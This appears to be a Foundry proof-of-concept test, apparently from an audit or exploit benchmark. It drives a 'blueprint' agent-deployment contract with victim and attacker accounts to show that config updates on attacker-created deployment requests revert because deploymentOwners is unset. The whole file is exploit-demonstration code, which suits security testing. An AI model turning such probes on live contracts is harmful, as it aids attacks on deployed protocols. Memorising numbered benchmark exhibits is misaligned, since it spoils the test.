// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L09_r1 is ExhibitHarness {
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant USER1 = address(0x1234);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _victim(USER1);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER1, 1000e18);
        vm.prank(USER1);
        mockToken.approve(address(blueprint), type(uint256).max);

        (bytes32 pid1, bytes32 rid1) = _setupLegitRequest();
        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid1, rid1, "newconfig"
        );
        vm.prank(USER1);
        bool okBefore = _probe("updateConfig", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe should succeed");

        (bytes32 pid2, bytes32 rid2) = _attackerCreateRequest();

        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid2, rid2, "newconfig2"
        );
        vm.prank(ATTACKER);
        bool okAfter = _probe("updateConfig", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert: deploymentOwners unset");
    }

    function _setupLegitRequest() internal returns (bytes32 pid, bytes32 rid) {
        pid = keccak256("legit-project");
        vm.prank(USER1);
        rid = blueprint.createAgentWithToken(pid, "proposal", WORKER, "server", address(mockToken));
        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(pid, rid, "proof");
    }

    function _attackerCreateRequest() internal returns (bytes32 pid, bytes32 rid) {
        pid = keccak256("attack-project");
        vm.prank(ATTACKER);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal2", "server2");
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, rid);
        vm.prank(WORKER);
        blueprint.submitProofOfDeployment(pid, rid, "proof2");
    }
}
